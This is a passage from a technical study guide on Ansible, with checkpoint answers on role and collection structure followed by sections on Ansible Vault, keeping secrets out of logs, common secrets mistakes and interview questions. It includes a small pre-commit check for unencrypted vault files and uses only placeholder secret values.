- "How do you structure automation for several teams and environments?"
- "How do you version and release shared Ansible content?" (SemVer, changelog, CI, Hub/Artifactory.)

### Checkpoint questions (20)

<details>
<summary>1. What are the standard subdirectories of an Ansible role, and how do `defaults/main.yml` and `vars/main.yml` differ (*Ansible: Up and Running*, Chapter 9)?</summary>

A role created with `ansible-galaxy role init gpu_driver` gets a standard set of subdirectories. The file you will edit most is `defaults/main.yml`. It holds the lowest-precedence variables, which form the role's public API, so `group_vars/`, `host_vars/` or play vars can easily override them. `vars/main.yml` is different. It ranks above inventory `group_vars` and `host_vars`, so use it only for internal constants or OS-specific mappings, such as `vars/Debian.yml`, that callers should not override. `tasks/main.yml` is the entry point, with files like `install.yml`, `configure.yml` and `validate.yml` beside it. The rest of the layout covers handlers (`handlers/main.yml`), templates (`*.j2`), static files, `meta/main.yml` for Galaxy info and dependencies, `meta/argument_specs.yml` for input validation, `library/` or `plugins/`, and `molecule/`.
</details>

<details>
<summary>2. Why should every variable and handler inside a role be prefixed with the role's name (`gpu_driver_branch`, `gpu_driver | reload persistence daemon`)?</summary>

Role variables and handler names are global to the play, not private to the role. If `gpu_driver` and `slurm_client` both define a variable called `version`, or a handler called `Restart daemon`, one of them silently overwrites or triggers the other. Prefix public variables with `role_`, such as `gpu_driver_branch`. Internal variables take the `__role_` prefix, such as `__gpu_driver_pkgs`. Handlers use `role | action`. Together these stop collisions between roles.
</details>

<details>
<summary>3. Where does Ansible look when a `copy` or `template` task inside `roles/database/tasks/main.yml` references a relative filename like `src: pg_hba.conf` (*Ansible: Up and Running*, Chapter 9)?</summary>

For `copy` and `script`, Ansible searches six paths in order, so you do not need a path prefix:
1. `./roles/database/files/pg_hba.conf`
2. `./roles/database/pg_hba.conf`
3. `./roles/database/tasks/files/pg_hba.conf`
4. `./roles/database/tasks/pg_hba.conf`
5. `./files/pg_hba.conf` (next to the playbook)
6. `./pg_hba.conf`

The `template` module checks `./roles/database/templates/` first. Only after that does it fall back to the playbook's `./templates/` directory.
</details>

<details>
<summary>4. How does `meta/argument_specs.yml` validate role inputs and generate documentation?</summary>

You define an entry point in `meta/argument_specs.yml`, such as `main:` or `validate:`, and give it an `options:` block. Each option can set `type:`, `required:`, `default:`, `choices:` and `description:`. Types include `str`, `int`, `bool`, `list` and `dict`. At run time, Ansible inserts a validation task at the very start of the role. If a caller passes a wrong type or an invalid choice, the run fails right away with a clear message. The same spec powers `ansible-doc -t role <role_name>`.
</details>

<details>
<summary>5. How do role `dependencies:` in `meta/main.yml` execute, when do they deduplicate, and why should deep dependency chains be avoided?</summary>

Roles under `dependencies:` in `roles/gpu_driver/meta/main.yml` run before `gpu_driver`'s own tasks. When several roles in one play depend on `common_base` with the same parameters, Ansible runs `common_base` only once. The exception is `allow_duplicates: true` in `common_base/meta/main.yml`. Keep dependencies minimal, and list roles explicitly in the playbook. That way operators can see the exact execution order at a glance.
</details>

<details>
<summary>6. Compare the three ways to invoke a role in a playbook: `roles:`, `import_role`, and `include_role`.</summary>

- **`roles:` at play level:** a classic declarative list. It runs after `pre_tasks` and before `tasks:`.
- **`ansible.builtin.import_role` inside `tasks:`:** Ansible processes it statically, at parse time, at that position in the task list. Tags and `when:` are copied to every task inside the role, and those tasks appear in `--list-tasks`.
- **`ansible.builtin.include_role` inside `tasks:`:** it runs dynamically, at runtime. It supports `loop:`, so you can run a role once per filesystem or vhost. It also accepts variable names decided at runtime, and `tasks_from: validate` calls one specific sub-entry point.
</details>

<details>
<summary>7. How do you make a role portable across multiple Linux distributions (`Ubuntu` vs. `RHEL/Rocky`)?</summary>

Keep `tasks/main.yml` free of a `when: ansible_os_family == ...` branch on every task. Instead, put OS-specific package names, service names and config paths in `vars/Ubuntu-22.yml`, `vars/Debian.yml` and `vars/RedHat.yml`. Load the most specific match at the top of `tasks/main.yml` with `include_vars: "{{ lookup('ansible.builtin.first_found', params) }}"`. Add an early `assert` that checks `ansible_facts['os_family']` against the supported list.
</details>

<details>
<summary>8. In the `kernel_tuning` role, why do we define both `kernel_tuning_sysctl` and `kernel_tuning_sysctl_extra: {}` in `defaults/main.yml`?</summary>

Ansible replaces dictionaries across precedence layers by default. For example, if a user sets `kernel_tuning_sysctl: { vm.dirty_ratio: 10 }` in `group_vars`, they wipe out the role's baseline keys, such as `vm.swappiness`, `vm.max_map_count` and `net.core.rmem_max`. The fix is `kernel_tuning_sysctl_extra: {}` in the defaults, together with the loop over `{{ kernel_tuning_sysctl | combine(kernel_tuning_sysctl_extra) | dict2items }}`. Callers can then add or override single keys and keep every baseline default.
</details>

<details>
<summary>9. Why shouldn't a reusable role hardcode inventory group names like `groups['gpu']` or `groups['slurm_controller']` inside its tasks and templates?</summary>

If a role hardcodes `groups['slurm_controller'][0]`, it breaks as soon as an environment names that group `slurm_master` or `control_plane`. Put the value in a default variable instead, such as `slurm_client_controller_host: "{{ groups['slurm_controller'][0] | default('') }}"` in `defaults/main.yml`. Then assert in `tasks/main.yml` that it is not empty. Callers can pass any hostname or group expression without editing the role.
</details>

<details>
<summary>10. Why should a driver or kernel role set a fact (`gpu_driver_reboot_required: true`) instead of rebooting the host unconditionally?</summary>

A GPU node often runs several roles in sequence: `common_base`, `kernel_tuning`, `gpu_driver`, then `container_toolkit`. If each role reboots right away, one run reboots the node several times. Worse, a role run outside a maintenance window can reboot an undrained production node. So the role exposes `role_allow_reboot: false` as a default and publishes `gpu_driver_reboot_required: true` as a fact. The top-level maintenance playbook can then drain the node and perform one consolidated reboot.
</details>

<details>
<summary>11. How does `requirements.yml` manage both third-party Roles and Collections (*Ansible: Up and Running*, Chapters 9 and 15)?</summary>

One `requirements.yml` file can hold two top-level lists. The `roles:` list pulls from Ansible Galaxy or Git URLs. A Git entry uses `scm: git` and `version: v2.3.0`. The `collections:` list pulls from Galaxy, Automation Hub or Git, and accepts version ranges such as `">=8.0.0,<10.0.0"`. Install each list into a project folder. Use `ansible-galaxy role install -r requirements.yml -p roles/` for roles, and `ansible-galaxy collection install -r requirements.yml -p collections/` for collections.
</details>

<details>
<summary>12. What is an Ansible Collection, and what can it package that a standalone Role cannot (*Ansible: Up and Running*, Chapter 15)?</summary>

An Ansible Collection is named `namespace.name`, such as `acme.gpu` or `community.general`. It is the standard distribution format. One collection can package roles, custom modules in `plugins/modules/`, module utilities in `plugins/module_utils/`, plugins of several kinds (filter, lookup, inventory, callback and connection), playbooks, documentation and `ansible-test` suites. All of it ships as one versioned, namespaced tarball, such as `acme-gpu-1.4.0.tar.gz`. Everything is then referenced by its FQCN, such as `acme.gpu.gpu_driver` and `acme.gpu.gpu_facts`.
</details>

<details>
<summary>13. What are the roles of `galaxy.yml` and `meta/runtime.yml` inside a Collection?</summary>

- **`galaxy.yml`** sits in the collection root. It declares the namespace, the name, the semantic version (`1.4.0`), the authors, the license and the collection dependencies, such as `community.general: ">=8.0.0"`. It also holds the `build_ignore` patterns that `ansible-galaxy collection build` uses.
- **`meta/runtime.yml`** declares the minimum supported `ansible-core` version, `requires_ansible: ">=2.15.0"`. It also holds plugin routing and redirects, which apply when you rename a module, along with deprecation warnings.
</details>

<details>
<summary>14. What are the commands to initialize, build, install locally, test, and publish a Collection (*Ansible: Up and Running*, Chapter 15)?</summary>

1. **Initialize the skeleton:** `ansible-galaxy collection init acme.gpu`
2. **Build the artifact:** `ansible-galaxy collection build`, which produces `acme-gpu-1.0.0.tar.gz`.
3. **Install locally for verification:** `ansible-galaxy collection install ./acme-gpu-1.0.0.tar.gz -p ./collections`
4. **Run the automated test suites:** `ansible-test sanity --docker default`, `ansible-test units` and `ansible-test integration`, all run from inside `ansible_collections/acme/gpu/`.
5. **Publish:** `ansible-galaxy collection publish ./acme-gpu-1.0.0.tar.gz --server automation_hub`, or to Galaxy, Artifactory or Pulp.
</details>

<details>
<summary>15. Where do you place a custom Filter Plugin or custom Module inside a Collection versus inside a standalone project (*Ansible: Up and Running*, Chapters 10 and 15)?</summary>

- **Inside a Collection (`ansible_collections/acme/gpu/`):** put custom modules in **`plugins/modules/`** and custom filter plugins in **`plugins/filter/`**. Reference them by FQCN, such as `acme.gpu.my_module` or `{{ x | acme.gpu.my_filter }}`.
- **In a standalone playbook repository:** put custom modules in **`library/`** and custom filters in **`filter_plugins/`**, next to the playbook. You can also set those locations in `ansible.cfg`.
</details>

<details>
<summary>16. Why should you prefer using explicit FQCNs (`acme.gpu.my_module`) in tasks over the play-level `collections:` search-list keyword (*Ansible: Up and Running*, Chapter 15)?</summary>

The play-level keyword is `collections: [our_namespace.her_collection]`. It lets tasks use short module names, such as `her_module:`. But when a play imports several collections, a short name leaves it unclear which collection provides the module. `ansible-lint`'s `fqcn` rule flags short names as well. Writing the full name, `our_namespace.her_collection.her_module`, on every task documents the source and is immune to namespace shadowing.
</details>

<details>
<summary>17. Where should environment inventories (`inventories/prod`, `group_vars`) and secrets live relative to shared Roles and Collections?</summary>

Shared roles and collections should be 100% environment-agnostic library code. Never commit production IP addresses, hostnames, `inventories/`, `group_vars/` or Vault secrets to a reusable role or collection repository. Keep `inventories/{prod,staging,lab}/`, `group_vars/`, Vault secrets and the top-level playbooks, such as `playbooks/site.yml`, in the platform environment repository. That repository then consumes version-pinned roles and collections through `requirements.yml`.
</details>

<details>
<summary>18. What is the recommended role execution order on a bare-metal GPU cluster node?</summary>

Consider how to order the roles in `playbooks/gpu_nodes.yml`, from the lowest hardware and OS layer up to the workload schedulers. Start with `common_base`, which handles repos, time sync with `chrony`, SSH and sudo hardening, users and storage mounts. Next comes `kernel_tuning`, covering the pinned kernel, sysctls, hugepages, kernel modules and the `nouveau` blacklist. Then `gpu_facts` and `gpu_driver` install the NVIDIA driver, `nvidia-persistenced`, Fabric Manager on NVSwitch nodes, MIG configuration and `nvidia-smi` validation. After that, `container_runtime` and `nvidia_container_toolkit` set up `containerd` or Docker, plus the `nvidia-ctk` CDI or runtime hook. Then `monitoring_agents` adds `node_exporter` and `dcgm-exporter`. Last, `slurm_client` or `kubelet` joins the cluster, but only after every GPU and runtime validation has passed.
</details>

<details>
<summary>19. When should a platform team keep a role inside `roles/` in their platform monorepo versus promoting it into a separate versioned Collection?</summary>

Keep a new role in the monorepo's `roles/` directory while it changes quickly and only one repository uses it. Promote it, along with any shared modules and filters, into a versioned collection such as `acme.gpu` once two or more repositories or teams consume it. Downstream teams can then pin tested versions, such as `1.4.0`, in `requirements.yml` and upgrade on their own schedule.
</details>

<details>
<summary>20. What security and supply-chain checks should you apply before adopting a third-party role or collection from Ansible Galaxy?</summary>

Ansible roles usually run with `become: true`, which means `root`, across your entire fleet, and on the control node through lookups and local tasks. Audit the source in `tasks/`, `handlers/`, `templates/`, `library/` and `plugins/` before you install it. Pin exact semantic versions, or commit SHAs, in `requirements.yml`, and never pull a floating `main` or an unpinned latest into CI or production. Mirror approved tarballs and repositories in a private Automation Hub, Pulp, Artifactory or Nexus proxy, so production never depends on public internet Galaxy or GitHub. Finally, run `ansible-lint` and Molecule integration tests against every version bump in CI before merging.
</details>

## 4.12 Ansible Vault and secrets management

### 2. Ansible Vault

Some secrets must live beside the playbooks that use them. Ansible Vault encrypts a whole file or a single value, so the repository can hold the secret safely. This section shows how to lay out the encrypted files, and how the vault password reaches the run without being written down anywhere.

Picture a file of database passwords that you want to keep in Git. Ansible Vault encrypts that file, so the stored ciphertext is safe to commit. Ciphertext is the scrambled form of the content, which looks like random characters to anyone without the key. It uses AES-256 in symmetric mode, which means one password both locks and unlocks the content. AES-256 is a widely used cipher with a 256-bit key. "Symmetric" here means the same secret does both jobs, as opposed to a public key that locks a message only the private key can open. That password is turned into the key through PBKDF2/HMAC. PBKDF2 is a deliberately slow way to turn a password into a key, so a guessing attack has to pay that cost on every attempt. Git keeps only the encrypted content, and you supply the password when you run.

This arrangement means the security of the file rests on the password, not on the repository. Anyone who can clone the repository gets the ciphertext. Only someone who also has the password gets the values. Keep that in mind when you decide where the password lives, because the password is now the most valuable thing in the project.

#### Files

You will mostly use a few `ansible-vault` subcommands on a single file. The block below shows each one, and the comments explain what it does.

```bash
ansible-vault create inventories/prod/group_vars/all/vault.yml     # opens $EDITOR on a new encrypted file
ansible-vault encrypt inventories/prod/group_vars/all/vault.yml    # encrypt an existing plaintext file
ansible-vault edit    inventories/prod/group_vars/all/vault.yml
ansible-vault view    inventories/prod/group_vars/all/vault.yml
ansible-vault decrypt inventories/prod/group_vars/all/vault.yml    # avoid; if you do, re-encrypt before commit
ansible-vault rekey   inventories/prod/group_vars/all/vault.yml    # change the password
ansible-playbook site.yml --ask-vault-pass                         # prompt
ansible-playbook site.yml --vault-password-file ~/.vault_pass_prod # file or executable script
```

An encrypted file starts with the header `$ANSIBLE_VAULT;1.1;AES256`, and the rest is hex ciphertext. Hex is a way of writing bytes as pairs of the characters 0 to 9 and a to f, which is why the body looks like a long string of those characters. The header is a label that tells Ansible what kind of file this is, and which format version and cipher to expect. With a vault ID label, the version becomes `1.2`, and the label itself appears in the header, so Ansible knows which password to try. Whole-file encryption also hides the variable names, so reviewers see only opaque blobs in a diff. They cannot tell what changed, or whether the change touched the database password or a harmless setting. That blindness is the cost of encrypting everything, and the next subsection shows a way to reduce it.

#### The `vault_` indirection pattern

Keep the secret in a vault file, and let the readable variable file point to it. A reviewer can read the variable names, while the values stay encrypted. The indirection also makes a diff show which variable changed, even though the value itself remains hidden from the review.

The trick is to separate plaintext references from encrypted values. Reviewers can read the plaintext file in a pull request, while the real secrets stay encrypted in another file. The plaintext file is a list of pointers. Each line says "the database password comes from the variable that begins with `vault_`." The encrypted file is the locked box that holds the actual values. A reviewer sees that `db_password` is now wired to a new source, and they never need the value to judge the change. Think of it as a label on a locked drawer. The label is public, and the drawer is not.

```yaml
# group_vars/all/vars.yml (plaintext, reviewed in PRs)
db_password: "{{ vault_db_password }}"
registry_token: "{{ vault_registry_token }}"
slurm_munge_key_b64: "{{ vault_munge_key_b64 }}"

# group_vars/all/vault.yml (encrypted)
vault_db_password: "s3cr3t..."
vault_registry_token: "ghp_..."
vault_munge_key_b64: "..."
```

Now `grep -r db_password` shows where the secret is used, and the value itself stays encrypted. Running `ansible-vault view` shows the vault names. The `group_vars/all/` directory layout, covered in 4.5, lets `vars.yml` and `vault.yml` sit side by side.

#### Encrypting single values

Sometimes a file holds one secret among many plain values. `encrypt_string` encrypts just that value, so the rest of the file stays readable.

```bash
ansible-vault encrypt_string --vault-id prod@prompt 'actual-secret' --name 'vault_db_password'
```

The command produces an inline `!vault |` block. You paste that block into a vars file. The file stays plaintext and diff-able, and only the secret value is encrypted. A reviewer can see that the line `vault_db_password` changed, while the block of ciphertext underneath it stays unreadable. Inline strings are convenient for a single value in a file that is otherwise plain. They are easy to scatter, though, and a scattered secret is one that nobody remembers to rotate. They are also harder to rekey, because each value must be re-encrypted on its own. Multi-line values need care too, since a key or a certificate can span many lines and an editor can quietly change the spacing. Many teams prefer one encrypted file per scope, so every secret for an environment sits in one known place.

#### Vault IDs: multiple passwords

One repository can hold several vault passwords if each one has a label. A label can separate environments, or separate roles of access.

```bash
ansible-vault encrypt --vault-id prod@prompt group_vars/prod/vault.yml
ansible-vault encrypt --vault-id dev@~/.vault_pass_dev group_vars/dev/vault.yml
ansible-playbook site.yml --vault-id dev@~/.vault_pass_dev --vault-id prod@prompt
```

Ansible tries the supplied passwords against each vault label. Each encrypted file names its label in the header, so Ansible does not have to guess. It looks up the matching password and uses it only for that file. You can set defaults in `ansible.cfg` with `vault_identity_list = dev@~/.vault_pass_dev, prod@~/.vault_pass_prod`, so a developer does not have to type the flags on every run. Separate passwords per environment mean a developer with dev access cannot decrypt prod. The prod password stays with fewer people, or only with the CI/AAP credential store. A useful test is to ask who would be affected if a laptop were stolen. With one shared password, the answer is every environment. With vault IDs, the answer is only the environments that laptop was trusted to open.

#### Providing the vault password without a human

A CI job cannot type a password at a prompt. The vault password has to come from a source that the job is allowed to read, and that source must not be the repository itself. The options below cover that gap, and each one moves the trust to a different place.

Pipelines cannot type a password, so the vault password has to come from somewhere else. There are three common options. Each one answers the same question differently, which is where the password is kept and who can reach it.

- A password file, passed with `--vault-password-file`, is the simplest. Protect it with `chmod 600`, which means only your own user can read it. Keep it out of the repository through `.gitignore`, and keep it out of backups and shared drives. The weakness is that the password now sits as plain text on disk, and anyone who can read your home folder can read it too.
- An executable client script is any executable file named `*-client`, or any executable passed as the password file. It prints the password to stdout, which is the standard output stream of the program. It fetches the password from your secret manager at run time, such as macOS Keychain, `pass`, 1Password CLI, AWS/GCP Secret Manager or HashiCorp Vault. This removes the plaintext password from disk, because the script asks the manager each time and nothing is saved. A vault ID client script receives `--vault-id label` and can select a password for each label.
- In CI or AAP, store the vault password as a masked CI secret, or as an AAP "Vault" credential. Masked means the CI system hides the value in its logs. AAP is Ansible Automation Platform, which keeps credentials in a store so that job templates can use them without showing them. Scope it to protected branches or environments, so a random feature branch cannot read the production password.

Ansible Vault has real limits. It is symmetric and static, so everyone with the password can decrypt everything it protects. It has no per-secret access control and no audit log, so you cannot tell from Vault alone who read which value. Rotating it means re-encrypting. It suits small teams and bootstrap secrets well. At scale, or for dynamic secrets, combine it with a secret manager, as section 4 describes.

### 3. Keeping secrets out of output

A secret is safe in an encrypted file and unsafe in a log. Logs, diffs and debug output all show task arguments by default. This section shows how to keep the value out of those outputs, so that good encryption is not undone by one verbose run.

A secret can leak through a task's own output, so you have to control what Ansible prints. Two settings do most of that work. The YAML below shows both.

```yaml
- name: Create database user
  community.postgresql.postgresql_user:
    name: "{{ db_user }}"
    password: "{{ db_password }}"
  no_log: true                       # hide args and results from output, logs and callbacks

- name: Render config containing secrets
  ansible.builtin.template:
    src: app.env.j2
    dest: /etc/fleetapp/app.env
    owner: root
    group: fleetapp
    mode: "0640"
  diff: false                        # do not print the rendered diff
  no_log: true
```

`no_log: true` hides a task's arguments and results from output, logs and callbacks. A callback is a plugin that receives each task's result and does something with it, such as writing a log file or sending a notification. Without `no_log`, every callback receives the password exactly as the task saw it. `diff: false` stops the rendered diff from printing. A diff shows the lines that changed, and when a template holds a password, the changed lines contain the password. Those two settings close the most obvious leaks. The others come from places you might not expect. Think of them as the doors you can see, followed by the windows and the vent that the house plans did not show.

The `--diff` flag and the `-v/-vvv` options print module arguments and rendered content. Set `diff: false` and `no_log: true` on sensitive tasks, and avoid running CI at `-vvv`. Results can leak too. A `register` on a sensitive task, followed by a later `debug` of that result, prints the secret. Callback plugins that write results to files or services can leak it as well, through `log_path`.

Secrets in `command` or `shell` arguments can leak in several ways. They appear in `ps`, in shell history, in audit logs such as `auditd`, and in the Ansible task arguments. Pass them through a file with mode 0600, through stdin, or through `environment:`. Beware: `environment:` values are visible in `/proc/PID/environ` to the same user and to root.

Env files and systemd units need the same care. Use `EnvironmentFile=` with mode 0600 or 0640, and the right owner. Avoid `Environment=SECRET=...` in world-readable unit files.

A failed task can print secrets into CI logs. `no_log` hides that output, but it also makes debugging harder, because you can no longer see the arguments that caused the failure. Disable it only in a controlled session, and never where logs are shared. Fact caching is another path, because `fact_caching` can persist secrets that were set as facts. A fact cache is a set of saved facts, written to disk so the next run does not need to collect them again. If a secret was stored as a fact, the cache may keep it long after the run ends. Use `cacheable: false` and protect the cache directory. Module errors can echo arguments too, so prefer `no_log` over trusting the module.

Editors may leave swap and backup files behind, such as `.swp` or `~`. A swap file is a copy of an open file that an editor writes to disk, and it can hold the decrypted text even after you close the editor. Configure `$EDITOR` and `.gitignore` to handle them. Shell history is the last path. Your shell keeps a list of every command you typed, so a secret typed on the command line stays in that list. If you run `encrypt_string` with the secret on the command line, the secret lands in history. Use stdin with `--stdin-name`, or a prompt, instead.

Treat `no_log: true` and `diff: false` as the default for any task that handles a secret.

### 9. Common mistakes

Secret mistakes rarely look dangerous when they happen. A password in a comment, a vault file committed without encryption, or a debug task that prints a token. Each one is easy to make and hard to undo, because the value has already been copied somewhere you cannot reach. A comment that says "temporary password, remove later" often outlives the project it was written for. A debug line that was meant for one afternoon can end up in a shared log for years. The common thread is that the mistake feels small in the moment and expensive afterwards.

Some mistakes involve the vault password itself. Teams commit it, store it beside the vault file, share it in chat, or use one password for every environment. Each of these hands the whole vault to anyone who finds the password.

Other mistakes leak the secrets inside encrypted files. Encrypting a file does not help if its contents leak through `-v`, `--diff`, `debug` or `register`. The same is true of secrets placed in CLI arguments, or in `Environment=` lines that other users can read.

Treating Ansible Vault as access control or as an audit tool is a mistake too. You should not rely on it for either, because it is neither.

Rotation fails in several ways. Some teams never rotate. Others rotate without overlap and cause outages. Some leave former employees' access in place.

Long-lived cloud keys in CI, instead of OIDC, are a mistake. So is copying secrets between systems until the source of truth is unclear, and cleaning Git history without revoking first. Default or shared BMC/IPMI passwords across the fleet are a mistake as well. Finally, disabling `no_log` permanently to debug, and forgetting to restore it, is a mistake too.

### 10. Interview angles

Secrets questions test judgement. Explain where a secret lives, who can read it, how it reaches a run, and how you would rotate it after a leak. Interviewers are less interested in the tool name than in the path a secret takes from its owner to the host, and in the places it could stop. A good answer walks that path out loud, and names the control at each step.

You will likely hear questions like these in interviews. Practise answering each one in your own words. The parenthetical notes list what a good answer covers.

- "How do you manage secrets in Ansible? Ansible Vault vs HashiCorp Vault vs SOPS."
- "How do you use vault IDs and non-interactive vault passwords in CI?"
- "How do you prevent secrets from showing up in logs and diffs?" A good answer covers `no_log`, `diff: false`, file modes and `EnvironmentFile`.
- "A token was committed. What do you do?" A good answer covers revoking, rotating, assessing, purging and preventing.
- "How do you manage BMC credentials for 1,000 servers?" A good answer covers unique passwords per device, a secret manager, dedicated accounts, isolation and rotation.
- "How do you give CI cloud access without static keys?" A good answer uses OIDC.
- "What are dynamic secrets and why do they matter?"
- "How do you rotate a credential without downtime?" A good answer uses overlap.

### Checkpoint questions (20)

<details>
<summary>1. What cipher and key derivation does Ansible Vault use, and what is the header format of an encrypted Vault file (Ansible: Up and Running, chapter 10)?</summary>

Ansible Vault uses symmetric AES-256 encryption (`AES256`). It derives the encryption and HMAC-SHA256 keys from the user's vault password through PBKDF2. Every encrypted file, and every inline `!vault |` block, starts with the ASCII header `$ANSIBLE_VAULT;1.1;AES256`. With a named `--vault-id` label, the header is `$ANSIBLE_VAULT;1.2;AES256;<vault-id>` instead. Hex-encoded ciphertext lines follow the header.
</details>

<details>
<summary>2. Compare the six main `ansible-vault` subcommands (`create`, `encrypt`, `view`, `edit`, `rekey`, `decrypt`) and `encrypt_string` (Ansible: Up and Running, chapter 10, Table 10-5).</summary>

- `ansible-vault create file.yml` opens `$EDITOR` so you can write a new file, then saves it encrypted on disk.
- `ansible-vault encrypt file.yml` encrypts an existing plaintext file in place.
- `ansible-vault view file.yml` decrypts to stdout or a pager, and leaves the encrypted file on disk untouched.
- `ansible-vault edit file.yml` decrypts to a temporary file in `$EDITOR`, then re-encrypts on save.
- `ansible-vault rekey file.yml` changes the vault password of an encrypted file.
- `ansible-vault decrypt file.yml` writes plaintext back to disk. Avoid it in Git working trees, and prefer `view` or `edit`.
- `ansible-vault encrypt_string --stdin-name 'vault_db_password'` reads one secret from `stdin`, which keeps it out of shell history, and outputs an inline `!vault |` YAML block.
</details>

<details>
<summary>3. What is the `vault_` indirection pattern (`group_vars/all/vars.yml` + `group_vars/all/vault.yml`), and why do teams use it?</summary>

When you encrypt a whole `vault.yml` file, its variable names are hidden inside the hex blob. That means `git diff` and `grep -rn db_password` cannot show which secrets exist or changed. The `vault_` indirection pattern fixes this with a `group_vars/all/` directory that holds two files.

1. `vars.yml` (plaintext) contains `db_password: "{{ vault_db_password }}"`.
2. `vault.yml` (encrypted) contains `vault_db_password: "s3cr3t..."`.

Variable names stay 100% greppable and reviewable in pull requests, while the secret values stay encrypted at rest.
</details>

<details>
<summary>4. How do Vault IDs (`--vault-id` and `vault_identity_list`) isolate `dev` and `prod` secrets in the same repository (Ansible: Up and Running, chapter 10)?</summary>

You encrypt `group_vars/dev/vault.yml` with `--vault-id dev@~/.vault_dev`, and `group_vars/prod/vault.yml` with `--vault-id prod@~/.vault_prod`. In `ansible.cfg`, you set `vault_identity_list = dev@~/.vault_dev, prod@~/.vault_prod`. Each file header records its label, such as `$ANSIBLE_VAULT;1.2;AES256;prod`. Developers can get only the `dev` vault password, so they can run dev and staging playbooks. The `prod` vault password stays with the production CI environment or the AWX credential store.
</details>

<details>
<summary>5. How can you supply a Vault password non-interactively without storing a plaintext `.vault_pass` file on disk?</summary>

If the file passed to `--vault-password-file`, or listed in `vault_identity_list`, has the executable bit set (`chmod +x`), Ansible runs it as a script. It reads the vault password from the script's stdout. A 5-line executable vault client script, such as `vault-pass-client.py`, does this. It receives `--vault-id <label>` when it is named `*-client`. The script can fetch the password on demand from macOS Keychain, `pass`, the 1Password CLI, or cloud or HashiCorp Vault, using your current SSO or OIDC session.
</details>

<details>
<summary>6. Why must tasks that handle secrets set BOTH `no_log: true` AND `diff: false`?</summary>

- `no_log: true` hides the task's input arguments and return dictionary. The output shows `Censored: 'the output has been hidden due to the fact that no_log: true was specified'` instead. This applies to stdout, `-vvv` output, callback plugins (`log_path`) and the target host's `/var/log/syslog`.
- `diff: false` stops `ansible-playbook --diff` (`-D`) from printing the before-and-after unified diff of rendered files from `template`, `copy` or `lineinfile`. Without it, a plaintext password could appear in CI pull-request comments.
</details>

<details>
<summary>7. Why should secrets never be passed via `command`/`shell` arguments or `Environment=SECRET=...` in systemd unit files?</summary>

- Command-line arguments are world-readable. Any unprivileged user or container on the host can read them through `/proc/<pid>/cmdline` or `ps aux`. They are also recorded permanently in `auditd` or syslog exec logs.
- Systemd unit files, such as `/etc/systemd/system/app.service`, are typically mode `0644`, so they are world-readable, and `systemctl show` displays them. Instead, render secrets into a dedicated `EnvironmentFile=/opt/fleetapp/shared/fleetapp.env`, with `owner: root`, `group: fleetapp` and `mode: "0600"` (or `"0640"`).
</details>

<details>
<summary>8. How can Ansible Fact Caching (`fact_caching = jsonfile` or `redis`) accidentally leak secrets, and how do you prevent it?</summary>

If a playbook fetches a secret and stores it with `set_fact: { db_password: "..." }`, the secret can end up in the fact cache. Check that `cacheable: false`, which is the default, stays in place. Then the secret is held in memory for the current run only, and never written to `.ansible_facts/` JSON files on disk. Also make sure any fact cache directory is `0700` and excluded in `.gitignore`.
</details>

<details>
<summary>9. Compare Ansible Vault, Mozilla SOPS (`community.sops`), and HashiCorp Vault / Cloud Secret Managers.</summary>

- Ansible Vault encrypts whole files or inline strings with one shared symmetric password. It needs no external infrastructure, which makes it ideal for small teams and bootstrap secrets. It has no per-secret audit trail and no dynamic secrets, and its whole-file diffs are opaque.
- SOPS (`community.sops`) encrypts only the values in YAML, JSON or ENV files, and leaves the keys in cleartext. That means `git diff` shows exactly which keys changed. It encrypts the data key for several recipients: AWS, GCP or Azure KMS keys, age keys, or PGP keys. That gives per-recipient IAM access control and KMS audit logs, with no Vault server to run.
- HashiCorp Vault and cloud secret managers are central API services. They offer fine-grained RBAC or IAM policies, full audit logs and automatic rotation. They also issue dynamic short-lived credentials, such as database leases, SSH CA certificates and cloud STS tokens.
</details>

<details>
<summary>10. Where does `lookup('community.hashi_vault.hashi_vault', ...)` execute, and how should CI authenticate to HashiCorp Vault?</summary>

Like every Ansible lookup, `hashi_vault` runs on the Ansible control node. That is the CI runner or the AWX execution node. In CI, never store a static root or long-lived `VAULT_TOKEN`. Instead, configure JWT or OIDC authentication on HashiCorp Vault, or use Cloud IAM Workload Identity. The CI job then exchanges its short-lived OIDC token for a narrowly scoped Vault token with a short TTL when the job starts.
</details>

<details>
<summary>11. Why are SSH Certificate Authorities (`Vault SSH CA`, `step-ca`, `Teleport`) superior to static SSH public keys for managing 1,000 GPU nodes?</summary>

With static SSH keys, when you onboard or offboard an engineer, you must run Ansible across all 1,000 nodes to update `~/.ssh/authorized_keys`. Rotating a compromised automation key means the same. Nodes that are offline for maintenance miss the revocation. With an SSH CA, each node trusts one CA file. Its `/etc/ssh/sshd_config` contains `TrustedUserCAKeys /etc/ssh/ca.pub`, set once at image build time. The control node or engineer exchanges an OIDC identity for a short-lived SSH certificate, for example one valid for 15 minutes. That certificate expires on its own, with no key churn on the hosts.
</details>

<details>
<summary>12. How should BMC (`Redfish` / `IPMI`) credentials be managed across a large GPU cluster?</summary>

BMC credentials give full out-of-band control of the hardware. That covers power off, virtual media boot, and BIOS or firmware flash. Four steps follow from that.

1. Change factory default passwords right away, during initial zero-touch provisioning.
2. Create a dedicated automation BMC account with least-privilege operator roles. Do not share `root` or `ADMIN`.
3. Generate unique passwords per BMC, or per rack or security zone. Store them in HashiCorp Vault or a secret manager, and fetch them at run time into `community.general.redfish_*` tasks with `no_log: true`.
4. Isolate BMC interfaces on an out-of-band management VLAN that tenant compute networks cannot reach.
</details>

<details>
<summary>13. How should a role generate and distribute a shared cluster key such as `/etc/munge/munge.key` for Slurm?</summary>

Generate the random key once. You can either store it in Vault or a secret manager, or generate it on the Slurm controller with `creates: /etc/munge/munge.key`. Then distribute it to compute nodes with `owner: munge`, `group: munge`, `mode: "0400"`, `no_log: true` and `diff: false`. A normal playbook run then never regenerates the key or overwrites the active key on running compute nodes. Only an explicit rotation play does that.
</details>

<details>
<summary>14. How do you write a `pre-commit` / CI guard that blocks accidentally committing an unencrypted `vault.yml` file?</summary>

Someone who runs `ansible-vault decrypt group_vars/prod/vault.yml`, instead of `ansible-vault edit`, can easily forget to encrypt the file again before `git commit`. Add a pre-commit hook and a required CI check. It inspects line 1 of every tracked file that matches `vault*.yml` or `*secret*.yml`.

```bash
for f in $(git ls-files | grep -E '(^|/)vault(\.|_)'); do
  head -n 1 "$f" | grep -q '^\$ANSIBLE_VAULT;' || { echo "UNENCRYPTED: $f"; exit 1; }
done
```

Pair this with gitleaks or trufflehog, which scan all diffs for high-entropy strings and known token prefixes.
</details>

<details>
